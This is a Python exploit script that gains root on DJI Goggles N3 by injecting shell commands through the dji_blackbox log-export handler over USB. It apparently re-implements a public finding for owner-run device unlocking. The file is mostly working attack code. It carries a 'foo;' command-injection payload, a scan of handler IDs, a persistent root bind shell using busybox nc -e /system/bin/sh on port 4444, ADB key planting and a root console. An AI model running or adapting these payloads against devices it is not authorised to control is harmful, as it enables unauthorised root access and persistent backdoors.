#!/usr/bin/env python3
"""N3 root entry via the stock dji_blackbox log-export RCE — Linux and Windows.

Independent re-implementation of the public E420Z finding
(github.com/E420Z/DJI-GOGGLE-N3-ADB-ROOT-SHELL-APP, docs/ROOT-EXPLOIT.md,
MIT+AGPL; tested by them on fw 0900 / 10.00.59.41 — OUR unit is fw
01.00.0900 (confirmed via getprop) — the live probe found the handler
alive (e8), commands run as uid 0).

Vector: DUML frame sender 0x0A -> 0x5D (dji_blackbox), cmd_set 0x19,
cmd_id 0x31, type 0x40, payload  01 02 00 <len> <client string> 00.
The handler copies the string into  "busybox df | grep <string>"  and
runs it with system() as uid 0 in u:r:dji_services:s0. Unquoted ⇒ shell
metacharacters work.

Reply codes: e8 = handler alive, grep found nothing (shell DID run);
00 = system() returned 0 (injected command succeeded); d7 = exporter busy;
e0 = no handler at that (cs,cid) on this build (ids may differ per build —
use --scan to relocate them rather than assuming absence).

Exit codes with --probe --send --yes:
  0  root ready (probe answered and `id -u` returned 0)
  1  device not reachable (unplugged, or pyusb/libusb0 stack broken)
  3  handler absent (e0) — run --scan to relocate it
  4  exporter busy (d7) — run --cancel, then retry
  5  no reply / silent
  6  handler alive but commands do not run as uid 0

Note: the channel returns only the shell EXIT STATUS. Command stdout is
not readable over DUML; write results to a file (e.g. /data/dji/out.txt)
and fetch it later, or enable ADB.

Modes (ALL dry-run by default; --send --yes required to transmit):
  --probe           ACTIVATE root over DUML: send the harmless "foo" probe,
                    then confirm that commands really run as uid 0, then
                    print a ROOT READY banner. In an interactive terminal it
                    also opens a tiny exit-code console (--no-console skips
                    it, --console forces it). This is the one command to run
                    after every goggles boot: no ADB, no USB-composition
                    change, nothing written to the device.
  --scan            sweep cmd_set 0x19 ids 0x00..0x7f with the "foo"
                    payload to locate the ext handler on OUR firmware
  --marker          foo;echo ODJI > /blackbox/system/odji_pwned.txt
                    then verify via blackbox listing (00 reply = exec)
  --cmd "C"         arbitrary command; MUST start with "foo;", < 255 B
  --shell           spawn persistent root shell on RNDIS 192.168.60.2:4444
                    (needs the RNDIS route up; connect with nc)
  --net-shell       give rndis0 its own link-local address (169.254.60.2/16)
                    and keep a root shell listening on 169.254.60.2:4444;
                    volatile only - a reboot removes both
  --enable-adb      stage the real ADB switch: pre-authorise ~/.android/
                    adbkey.pub, arm a watchdog, set service.adb.root, create
                    /data/wifi_factory, then setprop the composition to
                    rndis,mass_storage,bulk,acm,adb. setup_usb.sh is NOT used:
                    on mp_state=production + secure_debug=0 (fw 01.00.0900)
                    it always takes its no-adb branch. bulk+rndis stay in the
                    composition, so DUML and the net shell survive the switch;
                    if adb does not answer in --adb-wait seconds the watchdog
                    reboots to the stock composition. Needs the RNDIS net
                    shell (auto-started).

Safety: own hardware only. --probe/--net-shell write nothing (volatile ip and
a background netcat). --enable-adb writes only /data/misc/adb/adb_keys,
/adb_keys, /data/wifi_factory and /data/keep_adb, and is undone by a reboot.
Every frame is logged when OPENDJI_LOG_DIR (or --log-dir) is set.

Usage:
  exp_blackbox_rce.py --probe --send --yes            # activate root (one step)
  exp_blackbox_rce.py --probe --send --yes --no-console
  exp_blackbox_rce.py --scan  --send --yes
  exp_blackbox_rce.py --marker --send --yes
  exp_blackbox_rce.py --cmd "foo;id > /blackbox/system/odji_id.txt" --send --yes
  exp_blackbox_rce.py --shell --send --yes
"""
import argparse
import json
import os
import shutil
import socket
import subprocess
import sys
import time

try:
    from .duml.client import DumlClient
    from .duml.transport import (
        TransportError,
        UsbTransport,
        device_present,
        usb_diagnosis,
    )
except ImportError:  # running as a loose script (not as a package)
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    from duml.client import DumlClient          # noqa: E402
    from duml.transport import (                # noqa: E402
        TransportError,
        UsbTransport,
        device_present,
        usb_diagnosis,
    )

SRC = 0x0A          # blackbox service only answers sender 0x0a
DST = 0x5D          # dji_blackbox
CS, CID = 0x19, 0x31

LOG_DIR = os.environ.get("OPENDJI_LOG_DIR", "")


def build_payload(client_string: str) -> bytes:
    b = client_string.encode()
    if len(b) > 254:
        raise SystemExit("client string too long (>254)")
    return bytes([0x01, 0x02, 0x00, len(b) & 0xFF]) + b + b"\x00"


def device_alive() -> bool:
    # pyusb only: lsusb does not exist on Windows, and a preflight that
    # shells out to it reported "no N3 on USB bus" on every Windows run.
    return device_present()


PROBE_LABEL = "probe 19/31 'foo'"
ROOT_CHECK = "foo;id -u | grep -qx 0"
MAX_CLIENT = 254

# --- RNDIS network root shell ------------------------------------------------
# The goggles' rndis0 has 192.168.60.2, but the Windows host usually only has
# an APIPA address on that adapter. Both sides sit in 169.254.0.0/16 then, so
# adding one link-local address on the device is enough - no admin rights and
# no persistent change (a reboot drops the address and the listener).
NET_IFACE = "rndis0"
NET_DEV_IP = "169.254.60.2"
NET_DEV_CIDR = NET_DEV_IP + "/16"
NET_PORT = 4444
NET_SHELL_CMD = (
    "foo;ip addr add {cidr} dev {iface} 2>/dev/null; "
    "(grep -qi ':115C' /proc/net/tcp) || "
    "(while true; do /system/xbin/busybox nc -l -p {port} -e /system/bin/sh; "
    "done 2>/dev/null &); sleep 1; grep -qi ':115C' /proc/net/tcp"
).format(cidr=NET_DEV_CIDR, iface=NET_IFACE, port=NET_PORT)

ADB_KEY_DEFAULT = os.path.join(os.path.expanduser("~"), ".android", "adbkey.pub")
ADB_KEY_MAIN = "/data/misc/adb/adb_keys"
ADB_KEY_ALT = "/adb_keys"
WIFI_FACTORY = "/data/wifi_factory"
KEEP_ADB = "/data/keep_adb"


def tcp_open(host=NET_DEV_IP, port=NET_PORT, timeout=2.0) -> bool:
    """True when something accepts a TCP connection on host:port."""
    try:
        with socket.create_connection((host, port), timeout):
            return True
    except OSError:
        return False


def net_shell_run(cmd, timeout=15.0, attempts=3):
    """Run a multi-line script through the RNDIS root shell, return stdout.

    Retries while the response stays empty: right after tcp_open()'s bare
    connect+close the busybox nc listener may still be tearing down, so the
    next connection can be accepted and closed without any output (observed
    on fw 01.00.0900 when --enable-adb staged the key straight after the
    probe). A genuinely empty reply on the last attempt is returned as-is;
    the caller prints the more specific failure message.
    """
    out = ""
    last_exc = None
    for attempt in range(attempts):
        try:
            with socket.create_connection((NET_DEV_IP, NET_PORT), timeout) as sock:
                sock.settimeout(timeout)
                sock.sendall((cmd + "\nexit\n").encode())
                chunks = []
                while True:
                    try:
                        part = sock.recv(65536)
                    except OSError:
                        break
                    if not part:
                        break
                    chunks.append(part)
                out = b"".join(chunks).decode("utf-8", "replace")
        except OSError as exc:
            last_exc = exc
            out = ""
        if out.strip():
            return out
        time.sleep(0.5)
    if last_exc is not None and not out:
        print(f"!! net shell: {last_exc}", file=sys.stderr)
    return out


def setup_net_shell(ex, args=None) -> bool:
    """--net-shell: link-local address + listener, then verify from the host."""
    if args is not None:
        # the injected script sleeps 1 s before answering: widen the RX window
        old_wait, args.wait = args.wait, max(args.wait, 4.0)
        try:
            rep = ex(CS, CID, build_payload(NET_SHELL_CMD), "net shell 4444")
        finally:
            args.wait = old_wait
    else:
        rep = ex(CS, CID, build_payload(NET_SHELL_CMD), "net shell 4444")
    if rep is None:
        print("net shell: no reply (dry-run or silent)", file=sys.stderr)
        return False
    if rep[:1] != b"\x00":
        print(f"net shell: device refused the setup (reply {rep.hex()})",
              file=sys.stderr)
        return False
    if tcp_open():
        print(f"net shell: UP at {NET_DEV_IP}:{NET_PORT} (root, output visible)")
        return True
    print(f"net shell: listener did not answer on {NET_DEV_IP}:{NET_PORT}",
          file=sys.stderr)
    print("  hint: the RNDIS adapter needs an address in 169.254.0.0/16 on the "
          "host (APIPA usually is one)", file=sys.stderr)
    return False


def install_adb_key(key_path) -> bool:
    """Write the host public key into the device's adb_keys files."""
    try:
        with open(key_path, "r", encoding="utf-8") as fh:
            key = fh.read().strip()
    except OSError as exc:
        print(f"!! cannot read {key_path}: {exc}", file=sys.stderr)
        return False
    if not key:
        print(f"!! {key_path} is empty", file=sys.stderr)
        return False
    if "'" in key:
        print("!! adb key contains a single quote; refusing to inline it",
              file=sys.stderr)
        return False
    # NOTE: heredocs arrive EMPTY through the `nc -e sh` channel (the body
    # lines are swallowed before sh reads them), so the key is written with a
    # single-line printf instead. Verified on fw 01.00.0900.
    script = (
        "mkdir -p /data/misc/adb; chmod 700 /data/misc/adb; "
        "printf '%s\\n' '" + key + "' > " + ADB_KEY_MAIN + "; "
        "chmod 640 " + ADB_KEY_MAIN + "; "
        "cp " + ADB_KEY_MAIN + " " + ADB_KEY_ALT + " 2>/dev/null; "
        "wc -c < " + ADB_KEY_MAIN
    )
    out = net_shell_run(script)
    size = "".join(ch for ch in out if ch.isdigit())
    if not size or int(size) < 100:
        print(f"!! adb key staging failed (device said {out.strip()!r})",
              file=sys.stderr)
        return False
    print(f"adb key: {ADB_KEY_MAIN} = {size} B, copied to {ADB_KEY_ALT}")
    return True


def arm_watchdog(seconds=300) -> bool:
    """Background timer: unless /data/keep_adb exists, undo and reboot."""
    script = ("sh -c 'sleep {s}; [ -f {keep} ] || {{ rm -f {wf}; reboot; }}' "
              ">/dev/null 2>&1 & echo armed").format(
                  s=int(seconds), keep=KEEP_ADB, wf=WIFI_FACTORY)
    return "armed" in net_shell_run(script)


def adb_devices_present(adb) -> bool:
    try:
        out = subprocess.run([adb, "devices"], capture_output=True, text=True,
                             timeout=15).stdout
    except (OSError, subprocess.SubprocessError):
        return False
    return any(line.strip().endswith("\tdevice") for line in out.splitlines())


def report_no_net_shell() -> None:
    print("!! the ADB switch needs the RNDIS root shell", file=sys.stderr)
    print(f"   try: ip addr add {NET_DEV_CIDR} dev {NET_IFACE} on the device",
          file=sys.stderr)


def enable_adb(args, ex) -> int:
    """--enable-adb: pre-authorise, arm the watchdog, switch composition."""
    if not setup_net_shell(ex, args):
        report_no_net_shell()
        return 7
    if not install_adb_key(args.adb_key or ADB_KEY_DEFAULT):
        return 8
    if not arm_watchdog(args.adb_watchdog):
        print("!! watchdog not armed - refusing to drop DUML", file=sys.stderr)
        return 9
    print(f"watchdog: armed ({int(args.adb_watchdog)}s, keep-alive {KEEP_ADB})")
    try:
        # setup_usb.sh alone cannot enable ADB here: on mp_state=production +
        # secure_debug=0 (this fw) it always takes its no-adb branch and just
        # re-sets rndis,mass_storage,bulk,acm. Set the composition directly
        # instead (same recipe the Linux OpenDJI run uses): keep bulk+rndis so
        # DUML and the net shell survive the switch, add acm+adb, and set
        # service.adb.root so adbd serves a root shell.
        ex(CS, CID, build_payload(f"foo;setprop service.adb.root 1; "
                                  f"touch {WIFI_FACTORY}; "
                                  "setprop sys.usb.config none; sleep 1; "
                                  "setprop sys.usb.config "
                                  "rndis,mass_storage,bulk,acm,adb"), "switch to adb")
    except TransportError as exc:
        # The composition switch re-enumerates the goggles mid-read, which
        # kills the DUML bulk-IN endpoint; that IS the switch working, not a
        # failure. The adb polling below takes over from here.
        print(f"switch sent (DUML channel dropped on re-enumeration: {exc})")
    adb = os.environ.get("OPENDJI_ADB") or shutil.which("adb") or "adb"
    print(f"polling for an adb device ({int(args.adb_wait)}s) ...")
    deadline = time.monotonic() + args.adb_wait
    while time.monotonic() < deadline:
        if adb_devices_present(adb):
            subprocess.run([adb, "shell", "touch", KEEP_ADB], timeout=20)
            print(f"ADB UP - watchdog disarmed ({KEEP_ADB} created)")
            print("next: adb shell id   (uid 0 required)")
            return 0
        time.sleep(2)
    print(f"!! no adb within {int(args.adb_wait)}s - the watchdog restores the "
          f"stock composition after {int(args.adb_watchdog)}s", file=sys.stderr)
    return 10


def probe_verdict(payload):
    """Classify a --probe reply.

    Returns (exit_code, state, message) where state is one of
    "root" (00), "alive" (e8), "absent" (e0), "busy" (d7), "silent".
    """
    if not payload:
        return 5, "silent", "no reply from 19/31 (handler did not answer)"
    code = payload[0]
    if code == 0x00:
        return 0, "root", "00: handler alive, injected command returned 0"
    if code == 0xE8:
        return 0, "alive", "e8: handler alive, 'df | grep foo' ran (shell works)"
    if code == 0xE0:
        return 3, "absent", "e0: no handler at 19/31 on this build"
    if code == 0xD7:
        return 4, "busy", "d7: log exporter busy"
    return 5, "silent", f"unexpected reply {payload.hex()}"


def console_command(line: str) -> str:
    """Turn a console line into the injected command (adds the foo; prefix)."""
    line = line.strip()
    if line.startswith("foo;"):
        return line
    return "foo;" + line


def _interactive() -> bool:
    """Console only makes sense with a real terminal on both ends."""
    try:
        return sys.stdin.isatty() and sys.stdout.isatty()
    except Exception:
        return False


def print_banner(net_shell=None) -> None:
    line = "=" * 62
    print()
    print(line)
    print(" ROOT READY - uid 0 over the dji_blackbox DUML channel")
    print(line)
    print(" device : 2ca3:0020 (DJI Goggles N3)")
    print(" channel: DUML 0a -> 5d, cmd_set 0x19 cmd_id 0x31, type 0x40")
    print(" uid    : 0 (handler runs as u:r:dji_services:s0)")
    if net_shell:
        print(f" rndis  : root shell UP at {NET_DEV_IP}:{NET_PORT} (ephemeral)")
    elif net_shell is False:
        print(f" rndis  : root shell NOT reachable at {NET_DEV_IP}:{NET_PORT}")
    print(" adb    : NOT enabled - USB composition was not changed")
    print()
    print(" The channel returns the EXIT CODE of a command, not its output:")
    print("   00 = success, e8 = non-zero/failed.")
    print(" One-shot from another shell:")
    print('   python tools/duml/exp_blackbox_rce.py --cmd "foo;id" --send --yes')
    print(" Real ADB (changes the USB composition, reboot reverts):")
    print("   python tools/duml/exp_blackbox_rce.py --enable-adb --send --yes")
    print(line)


def run_console(ex) -> int:
    """Tiny exit-code console: line -> foo;<line> -> ok/fail."""
    print()
    print("root console - type a shell command and press Enter (:help for commands)")
    while True:
        try:
            line = input("root> ")
        except EOFError:
            print()
            return 0
        except KeyboardInterrupt:
            print()
            return 130
        line = line.strip()
        if not line:
            continue
        if line in ("exit", "quit"):
            return 0
        if line == ":help":
            print("  <cmd>   inject 'foo;<cmd>'; prints ok (exit 0) or fail")
            print("  :state  re-probe the handler and re-check uid")
            print("  :help   this text")
            print("  exit    leave (Ctrl+C / Ctrl+D also work)")
            print("  note: only the exit code comes back; stdout does not.")
            continue
        if line == ":state":
            code, _state, msg = probe_verdict(
                ex(CS, CID, build_payload("foo"), PROBE_LABEL))
            print(f"  probe: {msg}")
            if code:
                continue
            rep = ex(CS, CID, build_payload(ROOT_CHECK), "root check")
            ok = rep is not None and rep[:1] == b"\x00"
            print("  uid 0: " + ("yes" if ok else "NO"))
            continue
        cmd = console_command(line)
        if len(cmd) > MAX_CLIENT:
            print(f"  rejected: {len(cmd)} B > {MAX_CLIENT} (foo; prefix included)")
            continue
        rep = ex(CS, CID, build_payload(cmd), f"console {line!r}")
        if rep is None:
            print("  fail: no reply")
        elif rep[:1] == b"\x00":
            print("  ok")
        else:
            print(f"  fail: {rep.hex()}")


def activate(args, ex, probe_reply) -> int:
    """--probe --send --yes: verdict, uid check, banner, optional console."""
    code, state, msg = probe_verdict(probe_reply)
    print(f"probe: {msg}")
    if state == "absent":
        print("hint: run --scan --send --yes to relocate the handler",
              file=sys.stderr)
    elif state == "busy":
        print("hint: run --cancel --send --yes, then retry", file=sys.stderr)
    elif state == "silent":
        print("hint: re-plug USB / close DJI apps, then retry", file=sys.stderr)
    if code:
        return code

    rep = ex(CS, CID, build_payload(ROOT_CHECK), "root check")
    if rep is None:
        print("!! no reply to the uid check", file=sys.stderr)
        return 5
    if rep[:1] != b"\x00":
        print("!! handler works but 'id -u | grep -qx 0' failed "
              f"(reply {rep.hex()})", file=sys.stderr)
        return 6

    print_banner(None if args.no_net_shell else setup_net_shell(ex, args))
    if args.no_console or not (args.console or _interactive()):
        return 0
    return run_console(ex)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--probe", action="store_true")
    ap.add_argument("--cancel", action="store_true",
                    help="payload[0]=0x08 (log_export_cancel) to clear busy state")
    ap.add_argument("--stop", action="store_true",
                    help="payload[0]=0x02 (log_export_stop) to clear busy state")
    ap.add_argument("--scan", action="store_true")
    ap.add_argument("--marker", action="store_true")
    ap.add_argument("--shell", action="store_true")
    ap.add_argument("--net-shell", action="store_true",
                    help="RNDIS root shell at 169.254.60.2:4444 (volatile)")
    ap.add_argument("--no-net-shell", action="store_true",
                    help="do not bring up the RNDIS shell during --probe")
    ap.add_argument("--enable-adb", action="store_true",
                    help="pre-authorise adb, arm a watchdog, switch USB to "
                         "acm,adb (reboot reverts)")
    ap.add_argument("--adb-key", default=None,
                    help="host public key to pre-authorise "
                         "(default ~/.android/adbkey.pub)")
    ap.add_argument("--adb-wait", type=float, default=120.0,
                    help="seconds to wait for the adb device (default 120)")
    ap.add_argument("--adb-watchdog", type=float, default=300.0,
                    help="watchdog seconds before reverting the composition "
                         "unless /data/keep_adb exists (default 300)")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--raw", default=None,
                    help="send an arbitrary client string (recon of the "
                         "string filter; still <255 B, logged, --send --yes)")
    ap.add_argument("--send", action="store_true", help="actually transmit")
    ap.add_argument("--yes", action="store_true", help="owner confirmation")
    ap.add_argument("--console", action="store_true",
                    help="open the exit-code console after a successful probe")
    ap.add_argument("--no-console", action="store_true",
                    help="never open the console, even on a TTY")
    ap.add_argument("--wait", type=float, default=0.6)
    ap.add_argument("--log-dir", default=LOG_DIR,
                    help="optional directory for blackbox-rce.{txt,jsonl}")
    args = ap.parse_args()

    if not (args.probe or args.scan or args.marker or args.shell or args.cmd
            or args.cancel or args.stop or args.raw or args.net_shell
            or args.enable_adb):
        ap.error("pick a mode: --probe/--scan/--marker/--shell/--net-shell/"
                 "--enable-adb/--cmd/--cancel/--stop/--raw")
    if (args.marker or args.shell or args.cmd or args.scan or args.cancel
            or args.stop or args.raw or args.net_shell
            or args.enable_adb) and not (args.send and args.yes):
        ap.error("this mode transmits — require --send --yes (dry-run otherwise)")
    if args.probe and not (args.send and args.yes):
        print("DRY-RUN (add --send --yes to transmit)")

    if args.cmd is not None:
        if not args.cmd.startswith("foo;"):
            raise SystemExit('refusing: --cmd must start with "foo;" (dedup prefix)')
        if len(args.cmd) > 254:
            raise SystemExit("refusing: command too long (>254)")
    if args.raw is not None and len(args.raw) > 254:
        raise SystemExit("refusing: raw string too long (>254)")

    if args.log_dir:
        os.makedirs(args.log_dir, exist_ok=True)
        logpath = os.path.join(args.log_dir, "blackbox-rce.txt")
        jlog = os.path.join(args.log_dir, "blackbox-rce.jsonl")
    else:
        logpath = os.devnull
        jlog = os.devnull

    if not device_alive():
        hint = usb_diagnosis()
        if hint:
            # A broken USB stack looks exactly like an unplugged device, so
            # report the stack problem instead of blaming the cable.
            print("cannot reach 2ca3:0020 (USB stack problem)", file=sys.stderr)
            print(f"USB stack: {hint}", file=sys.stderr)
        else:
            print("no N3 on USB bus (2ca3:0020)", file=sys.stderr)
        return 1

    def ctrl_payload(byte0: int) -> bytes:
        return bytes([byte0, 0x02, 0x00, 0x03]) + b"foo" + b"\x00"

    cmds: list[tuple[int, int, bytes, str]] = []
    if args.cancel:
        cmds.append((CS, CID, ctrl_payload(0x08), "cancel(08)"))
    if args.stop:
        cmds.append((CS, CID, ctrl_payload(0x02), "stop(02)"))
    if args.scan:
        for cid in range(0x00, 0x80):
            cmds.append((CS, cid, build_payload("foo"), f"scan 19/{cid:02x}"))
        # in case the ext table moved to another cmd_set on this build:
        # every set at the known id 0x31
        for cs in range(0x00, 0x100):
            if cs != CS:
                cmds.append((cs, 0x31, build_payload("foo"), f"scan {cs:02x}/31"))
    if args.probe:
        cmds.append((CS, CID, build_payload("foo"), PROBE_LABEL))
    if args.marker:
        cmds.append((CS, CID, build_payload(
            "foo;echo ODJI > /blackbox/system/odji_pwned.txt"), "marker"))
    if args.shell:
        cmds.append((CS, CID, build_payload(
            "foo;(while true; do /system/xbin/busybox nc -l -p 4444 "
            "-e /system/bin/sh; done 2>/dev/null &)"), "shell:4444"))
    if args.cmd:
        cmds.append((CS, CID, build_payload(args.cmd), f"cmd {args.cmd!r}"))
    if args.raw is not None:
        cmds.append((CS, CID, build_payload(args.raw), f"raw {args.raw!r}"))

    with open(logpath, "a", buffering=1) as log, \
            open(jlog, "a", buffering=1) as jl, \
            UsbTransport.find() as t:
        client = DumlClient(t, source=SRC, seq=0xE000)
        log.write(f"# {time.strftime('%H:%M:%S')} blackbox-rce run: "
                  f"{[(f'{c:#04x}/{i:#04x}', n) for c, i, _, n in cmds]}\n")

        def ex(cs, cid, payload, label):
            if not args.send:
                print(f"DRY  0a->5d {cs:02x}/{cid:02x} payload={payload.hex()}  [{label}]")
                return None
            req = client.send(DST, cs, cid, payload, cmd_type=0x40)
            log.write(f"TX 0a->5d seq={req.seq:#06x} {cs:02x}/{cid:02x} "
                      f"[{len(payload)}B] {payload.hex()}\n")
            frames = []
            end = time.monotonic() + args.wait
            while time.monotonic() < end:
                frames.extend(client.drain(0.1))
            for fr in frames:
                log.write(f"RX {fr.sender:02x}->{fr.receiver:02x} "
                          f"seq={fr.seq:#06x} t={fr.cmd_type:#04x} "
                          f"{fr.cmd_set:02x}/{fr.cmd_id:02x} "
                          f"[{len(fr.payload)}B] {fr.payload.hex()}\n")
            reps = [f for f in frames if f.seq == req.seq
                    and (f.cmd_set, f.cmd_id) == (cs, cid)]
            if reps:
                pl = reps[0].payload
                jl.write(json.dumps({"t": round(time.time(), 3), "label": label,
                                     "cs": f"{cs:#04x}", "cid": f"{cid:#04x}",
                                     "reply": pl.hex()}) + "\n")
                jl.flush()
                tag = {b"\xe8": "e8 (handler ALIVE, df|grep failed = shell ran)",
                       b"\x00": "00 (system() returned 0 = injected cmd OK)",
                       b"\xd7": "d7 (exporter busy)",
                       b"\xe0": "e0 (no handler here)"}.get(pl, pl.hex())
                print(f"RX   {cs:02x}/{cid:02x} [{label}]: {len(pl)}B -> {tag}")
                return pl
            print(f"RX   {cs:02x}/{cid:02x} [{label}]: silent")
            return None

        probe_reply = None
        gone = False
        for cs, cid, payload, label in cmds:
            if not device_alive():
                print("!! device gone")
                gone = True
                break
            try:
                rep = ex(cs, cid, payload, label)
                if label == PROBE_LABEL:
                    probe_reply = rep
            except TransportError as exc:
                print(f"!! transport error on {cs:02x}/{cid:02x}: {exc}")
                log.write(f"# transport error: {exc}\n")
                if not device_alive():
                    print("!! device gone mid-run")
                    gone = True
                    break
            time.sleep(0.15)

        if args.probe and args.send:
            if probe_reply is None and gone:
                return 1
            rc = activate(args, ex, probe_reply)
            if rc:
                return rc
        if args.enable_adb:
            return enable_adb(args, ex)
        if args.net_shell:
            return 0 if setup_net_shell(ex, args) else 7

    if args.log_dir:
        print(f"log: {logpath} / {jlog}")
    if args.marker and args.send:
        print("verify marker via ADB or blackbox export listing")
    if args.shell and args.send:
        print("connect root shell with:  nc 192.168.60.2 4444   (RNDIS route must be up)")
    return 0


if __name__ == "__main__":
    sys.exit(main())

